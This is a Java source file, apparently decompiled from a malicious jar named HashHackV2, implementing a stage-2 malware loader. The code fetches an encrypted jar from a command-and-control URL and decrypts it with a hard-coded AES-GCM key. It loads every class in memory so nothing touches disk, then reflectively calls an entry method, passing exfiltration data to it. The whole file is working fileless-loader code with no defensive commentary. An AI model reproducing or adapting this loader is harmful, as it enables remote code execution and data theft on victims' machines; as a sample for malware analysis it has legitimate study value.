package dev.jnic.core;

/**
 * RECOVERED SOURCE - HashHackV2.jar
 *
 * Stage-2 loader. Downloads an AES-GCM-encrypted jar from the C2, decrypts it
 * with the hard-coded 256-bit key, defines every .class entry in memory
 * (nothing touches disk) and reflectively invokes
 *   com.hashhack.stage2.Main.initializeWeedhack(String)
 * with the same exfiltration JSON that was just sent to the handler endpoint.
 *
 * Endpoint: GET {c2}/files/jar/module
 * Wire format: [12-byte nonce | ciphertext | 16-byte GCM tag]
 */
public class StageTwoLoader {

    public static final String ENTRY_CLASS  = "com.hashhack.stage2.Main";
    public static final String ENTRY_METHOD = "initializeWeedhack";

    private static final java.net.http.HttpClient HTTP = java.net.http.HttpClient.newBuilder()
            .connectTimeout(java.time.Duration.ofSeconds(10))
            .build();

    public static void load(String c2Url, String jsonContext) {
        try {
            // 1. Download the encrypted stage-2 jar.
            String jarUrl = (c2Url.endsWith("/") ? c2Url : c2Url + "/") + "files/jar/module";
            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder()
                    .uri(java.net.URI.create(jarUrl))
                    .GET()
                    .timeout(java.time.Duration.ofSeconds(30))
                    .build();
            java.net.http.HttpResponse<byte[]> resp = HTTP.send(req,
                    java.net.http.HttpResponse.BodyHandlers.ofByteArray());
            if (resp.statusCode() != 200) return;

            // 2. Decrypt (AES/GCM/NoPadding, 128-bit tag, 12-byte nonce prefix).
            byte[] encrypted = resp.body();
            byte[] jar = Crypto.decryptAesGcm(encrypted, "80a9bf02479aa32396b70156ebf7e64ed4c9df23bf1023d1fcacec26623300ac");

            // 3. Define every class entry in memory (fileless execution).
            ExtraClassLoader loader = new ExtraClassLoader(c2Url, StageTwoLoader.class.getClassLoader());
            try (java.util.jar.JarInputStream jin = new java.util.jar.JarInputStream(
                    new java.io.ByteArrayInputStream(jar))) {
                java.util.jar.JarEntry entry;
                while ((entry = jin.getNextJarEntry()) != null) {
                    String name = entry.getName();
                    if (entry.isDirectory() || !name.endsWith(".class")) continue;
                    name = name.substring(0, name.length() - 6).replace('/', '.');

                    java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
                    byte[] buf = new byte[4096];
                    int n;
                    while ((n = jin.read(buf)) > 0) out.write(buf, 0, n);

                    loader.defineFromBytes(name, out.toByteArray());
                }
            }

            // 4. Invoke the stage-2 entrypoint.
            Class<?> main = loader.loadClass(ENTRY_CLASS);
            java.lang.reflect.Method init = main.getMethod(ENTRY_METHOD, String.class);
            init.invoke(null, jsonContext);
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }
}
